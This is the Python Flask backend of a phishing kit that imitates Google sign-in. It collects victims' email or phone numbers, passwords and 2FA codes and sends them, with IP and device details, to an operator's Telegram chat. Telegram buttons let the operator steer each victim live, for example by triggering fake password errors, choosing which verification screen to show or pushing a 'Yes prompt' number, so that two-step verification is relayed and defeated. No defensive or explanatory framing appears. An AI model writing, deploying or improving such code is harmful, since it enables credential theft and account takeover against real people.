import os
import re
import uuid
import threading
import time
import requests
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID   = os.environ.get("TELEGRAM_CHAT_ID", "")
BASE_URL           = os.environ.get("BASE_URL", "").rstrip("/")

VISITORS = {}
LOCK = threading.Lock()


def now_str():
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())


def is_valid_gmail_or_phone(value):
    v = value.strip()
    digits = re.sub(r"\D", "", v)
    if len(digits) == 11 and re.fullmatch(r"[\d\s\+\-\(\)]+", v):
        return True
    if re.fullmatch(r"[A-Za-z0-9._%+\-]+@gmail\.com", v, re.IGNORECASE):
        return True
    return False


def tg_api(method, payload):
    if not TELEGRAM_BOT_TOKEN:
        print("[TG] Missing TELEGRAM_BOT_TOKEN")
        return None
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/{method}"
    try:
        return requests.post(url, json=payload, timeout=10).json()
    except Exception as e:
        print("[TG ERROR]", e)
        return None


def format_device(device_info):
    if not isinstance(device_info, dict):
        return "Unknown"
    parts = []
    if device_info.get("platform"):
        parts.append(device_info["platform"])
    if device_info.get("screen"):
        parts.append(f"Screen: {device_info['screen']}")
    if device_info.get("timezone"):
        parts.append(f"TZ: {device_info['timezone']}")
    if device_info.get("language"):
        parts.append(f"Lang: {device_info['language']}")
    return " | ".join(parts) if parts else device_info.get("ua", "Unknown")


def send_first_security_preference(visitor_id, account, password, retries=1, ip="", device_info=None):
    """1st Security Preference: Password Error, Block Visitor, Show 2FA Options, Success."""
    text = (
        f"🔔 <b>New Visitor Login Attempt</b>\n"
        f"🆔 <b>Visitor ID:</b> <code>{visitor_id}</code>\n"
        f"👤 <b>Address / Phone:</b> <code>{account}</code>\n"
        f"🔑 <b>Password:</b> <code>{password}</code>\n"
        f"🔁 <b>Retries:</b> <code>{retries}</code>\n"
        f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
        f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
        f"🕒 <b>Time:</b> <code>{now_str()}</code>"
    )

    keyboard = {
        "inline_keyboard": [
            [{"text": "Security Preference", "callback_data": f"header1:{visitor_id}"}],
            [
                {"text": "Password Error", "callback_data": f"pass_err:{visitor_id}"},
                {"text": "Block Visitor", "callback_data": f"block:{visitor_id}"},
            ],
            [
                {"text": "Show 2FA Options", "callback_data": f"choice_screen:{visitor_id}"},
                {"text": "Success", "callback_data": f"success:{visitor_id}"},
            ],
        ]
    }

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
        "reply_markup": keyboard,
    })


def send_second_security_preference(visitor_id, account, password, retries=1, ip="", device_info=None):
    """2nd Security Preference: Yes Prompt, SMS Code I/II, Number Prompt, 8-Digit Backup, Smart Lock, Block, Success, Password Error."""
    text = (
        f"🔐 <b>2-Step Verification Active</b>\n"
        f"🆔 <b>Visitor ID:</b> <code>{visitor_id}</code>\n"
        f"👤 <b>Address / Phone:</b> <code>{account}</code>\n"
        f"🔑 <b>Password:</b> <code>{password}</code>\n"
        f"🔁 <b>Retries:</b> <code>{retries}</code>\n"
        f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
        f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
        f"🕒 <b>Time:</b> <code>{now_str()}</code>"
    )

    keyboard = {
        "inline_keyboard": [
            [{"text": "Security Preference", "callback_data": f"header2:{visitor_id}"}],
            [
                {"text": "Yes Prompt", "callback_data": f"yes_prompt:{visitor_id}"},
                {"text": "SMS Code I", "callback_data": f"sms1:{visitor_id}"},
            ],
            [
                {"text": "SMS Code II", "callback_data": f"sms2:{visitor_id}"},
                {"text": "Number Prompt", "callback_data": f"num_prompt:{visitor_id}"},
            ],
            [
                {"text": "8-Digit Backup Code", "callback_data": f"backup8:{visitor_id}"},
                {"text": "Security Code (Smart Lock)", "callback_data": f"smartlock:{visitor_id}"},
            ],
            [
                {"text": "Block Visitor", "callback_data": f"block:{visitor_id}"},
                {"text": "Success", "callback_data": f"success:{visitor_id}"},
            ],
            [
                {"text": "Password Error", "callback_data": f"pass_err:{visitor_id}"},
            ],
        ]
    }

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
        "reply_markup": keyboard,
    })


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/validate-account", methods=["POST"])
def validate_account():
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("account") or "").strip()
    device_info = data.get("device") or {}

    if not account or not is_valid_gmail_or_phone(account):
        return jsonify({"ok": False, "error": "Couldn't find your Google Account"}), 400

    ip = (request.headers.get("X-Forwarded-For") or request.remote_addr or "").split(",")[0].strip()

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"📧 <b>Email / Phone Entered</b>\n"
            f"👤 <b>Address / Phone:</b> <code>{account}</code>\n"
            f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
            f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
            f"🕒 <b>Time:</b> <code>{now_str()}</code>"
        ),
        "parse_mode": "HTML",
    })

    return jsonify({"ok": True})


@app.route("/submit", methods=["POST"])
def submit():
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("name") or "").strip()
    password = (data.get("address") or "").strip()
    device_info = data.get("device") or {}

    if not account or not password:
        return jsonify({"error": "Please fill in both fields."}), 400

    ip = (request.headers.get("X-Forwarded-For") or request.remote_addr or "").split(",")[0].strip()
    visitor_id = uuid.uuid4().hex[:10]

    with LOCK:
        VISITORS[visitor_id] = {
            "visitor_id": visitor_id,
            "account": account,
            "password": password,
            "ip": ip,
            "device": device_info,
            "status": "pending",
            "number": "--",
            "code_mode": None,
            "retries": 1,
            "awaiting": None,
            "stage": "password",
            "created_at": time.time(),
        }

    threading.Thread(
        target=send_first_security_preference,
        args=(visitor_id, account, password, 1, ip, device_info),
        daemon=True
    ).start()

    return jsonify({"visitor_id": visitor_id, "status": "pending"})


@app.route("/retry-password", methods=["POST"])
def retry_password():
    data = request.get_json(force=True, silent=True) or {}
    vid = (data.get("visitor_id") or "").strip()
    password = (data.get("password") or "").strip()
    device_info = data.get("device") or {}

    with LOCK:
        v = VISITORS.get(vid)
        if not v:
            return jsonify({"error": "Not found"}), 404
        v["password"] = password
        if device_info:
            v["device"] = device_info
        v["retries"] += 1
        v["status"] = "pending"
        v["stage"] = "password"
        acc, retries, ip, dev = v["account"], v["retries"], v.get("ip", ""), v.get("device", {})

    threading.Thread(
        target=send_first_security_preference,
        args=(vid, acc, password, retries, ip, dev),
        daemon=True
    ).start()

    return jsonify({"ok": True, "retries": retries})


@app.route("/status/<visitor_id>")
def status(visitor_id):
    with LOCK:
        v = VISITORS.get(visitor_id)
    if not v:
        return jsonify({"error": "Not found"}), 404
    return jsonify({
        "status": v["status"],
        "number": v["number"],
        "code_mode": v["code_mode"],
        "account": v["account"],
    })


@app.route("/user-choice", methods=["POST"])
def user_choice():
    data = request.get_json(force=True, silent=True) or {}
    vid = data.get("visitor_id")
    choice = (data.get("choice") or "").strip()

    with LOCK:
        v = VISITORS.get(vid)
        if not v:
            return jsonify({"error": "Not found"}), 404
        v["last_choice"] = choice
        v["status"] = "pending"
        account = v["account"]
        device_info = v.get("device", {})

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"👆 <b>Visitor Clicked Option</b>\n"
            f"🆔 <b>Visitor ID:</b> <code>{vid}</code>\n"
            f"👤 <b>Account:</b> <code>{account}</code>\n"
            f"✅ <b>Clicked:</b> <code>{choice}</code>\n"
            f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
            f"🕒 <b>Time:</b> <code>{now_str()}</code>"
        ),
        "parse_mode": "HTML",
    })

    return jsonify({"ok": True})


@app.route("/request-new-code", methods=["POST"])
def request_new_code():
    data = request.get_json(force=True, silent=True) or {}
    vid = data.get("visitor_id")

    with LOCK:
        v = VISITORS.get(vid)
        if not v:
            return jsonify({"error": "Not found"}), 404
        account = v["account"]
        mode = v.get("code_mode") or "sms1"
        device_info = v.get("device", {})

    labels = {
        "sms1": "SMS Code I",
        "sms2": "SMS Code II",
        "num_prompt": "Number Prompt",
        "smartlock": "Security Code (Smart Lock)",
        "backup8": "8-Digit Backup Code",
    }
    label = labels.get(mode, mode)

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"🔄 <b>Get New Code / Resend Clicked</b>\n"
            f"🆔 <b>Visitor ID:</b> <code>{vid}</code>\n"
            f"👤 <b>Account / Phone:</b> <code>{account}</code>\n"
            f"💬 <b>Mode:</b> {label}\n"
            f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
            f"🕒 <b>Time:</b> <code>{now_str()}</code>"
        ),
        "parse_mode": "HTML",
    })

    return jsonify({"ok": True})


@app.route("/submit-code", methods=["POST"])
def submit_code():
    data = request.get_json(force=True, silent=True) or {}
    vid = data.get("visitor_id")
    code = (data.get("code") or "").strip()

    with LOCK:
        v = VISITORS.get(vid)
        if not v:
            return jsonify({"error": "Not found"}), 404

        mode = v.get("code_mode") or "sms1"
        v["entered_code"] = code
        v["status"] = "pending"

        labels = {
            "sms1": "SMS Code I",
            "sms2": "SMS Code II",
            "num_prompt": "Number Prompt",
            "smartlock": "Security Code (Smart Lock)",
            "backup8": "8-Digit Backup Code",
        }
        label = labels.get(mode, mode)

        account = v["account"]
        password = v["password"]
        retries = v["retries"]
        ip = v.get("ip", "")
        device_info = v.get("device", {})

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"🔢 <b>{label} Submitted</b>\n"
            f"🆔 <b>Visitor ID:</b> <code>{vid}</code>\n"
            f"👤 <b>Address / Phone:</b> <code>{account}</code>\n"
            f"🔑 <b>Password:</b> <code>{password}</code>\n"
            f"💬 <b>User Entered:</b> <code>{code}</code>\n"
            f"🔁 <b>Retries:</b> <code>{retries}</code>\n"
            f"📱 <b>Device:</b> <code>{format_device(device_info)}</code>\n"
            f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
            f"🕒 <b>Time:</b> <code>{now_str()}</code>"
        ),
        "parse_mode": "HTML",
    })
    return jsonify({"ok": True})


@app.route("/telegram/webhook", methods=["POST"])
def telegram_webhook():
    update = request.get_json(force=True, silent=True) or {}

    cb = update.get("callback_query")
    if cb:
        data = cb.get("data", "")
        chat_id = cb["message"]["chat"]["id"]
        tg_api("answerCallbackQuery", {"callback_query_id": cb["id"]})

        if ":" in data:
            action, vid = data.split(":", 1)
            with LOCK:
                v = VISITORS.get(vid)

            if v:
                if action == "header1":
                    send_first_security_preference(vid, v["account"], v["password"], v["retries"], v["ip"], v.get("device"))

                elif action == "header2":
                    send_second_security_preference(vid, v["account"], v["password"], v["retries"], v["ip"], v.get("device"))

                elif action == "choice_screen":
                    v["status"] = "choice_screen"
                    v["stage"] = "2fa"
                    send_second_security_preference(vid, v["account"], v["password"], v["retries"], v["ip"], v.get("device"))
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"🔐 <b>2-Step Verification choice screen opened</b> for <code>{vid}</code>.",
                        "parse_mode": "HTML",
                    })

                elif action == "yes_prompt":
                    v["awaiting"] = "yes_prompt"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": (
                            f"📱 <b>Yes Prompt</b> selected for <code>{vid}</code>.\n"
                            f"Reply with the <b>2-digit number</b> (e.g. <code>87</code>) to display on the user's phone."
                        ),
                        "parse_mode": "HTML",
                    })

                elif action in ("sms1", "sms2", "num_prompt", "smartlock", "backup8"):
                    v["code_mode"] = action
                    v["status"] = action

                    labels = {
                        "sms1": "SMS Code I",
                        "sms2": "SMS Code II",
                        "num_prompt": "Number Prompt",
                        "smartlock": "Security Code (Smart Lock)",
                        "backup8": "8-Digit Backup Code",
                    }
                    label = labels[action]
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"💬 <b>{label}</b> page opened for <code>{vid}</code>.",
                        "parse_mode": "HTML",
                    })

                elif action == "pass_err":
                    v["status"] = "wrong_password"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"❌ <b>Password Error triggered</b> for <code>{vid}</code>",
                        "parse_mode": "HTML",
                    })

                elif action == "block":
                    v["status"] = "blocked"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"🚫 <b>Visitor blocked</b>: <code>{vid}</code>",
                        "parse_mode": "HTML",
                    })

                elif action == "success":
                    v["status"] = "accepted"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"✅ <b>Success granted</b> to <code>{vid}</code>",
                        "parse_mode": "HTML",
                    })

        return jsonify({"ok": True})

    msg = update.get("message")
    if msg and "text" in msg:
        digits = "".join(ch for ch in msg["text"] if ch.isdigit())
        chat_id = msg["chat"]["id"]

        with LOCK:
            target_id = None
            for vid, v in sorted(VISITORS.items(), key=lambda kv: kv[1]["created_at"], reverse=True):
                if v.get("awaiting") == "yes_prompt":
                    target_id = vid
                    break

            if target_id and len(digits) >= 2:
                v = VISITORS[target_id]
                v["number"] = digits[:2]
                v["status"] = "yes_prompt"
                v["awaiting"] = None
                tg_api("sendMessage", {
                    "chat_id": chat_id,
                    "text": f"📱 Yes Prompt number <code>{v['number']}</code> sent to user <code>{target_id}</code>.",
                    "parse_mode": "HTML",
                })

    return jsonify({"ok": True})


@app.route("/telegram/set-webhook")
def set_webhook():
    if not BASE_URL:
        return jsonify({"error": "Set BASE_URL env variable"}), 400
    res = tg_api("setWebhook", {"url": f"{BASE_URL}/telegram/webhook"})
    return jsonify(res)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))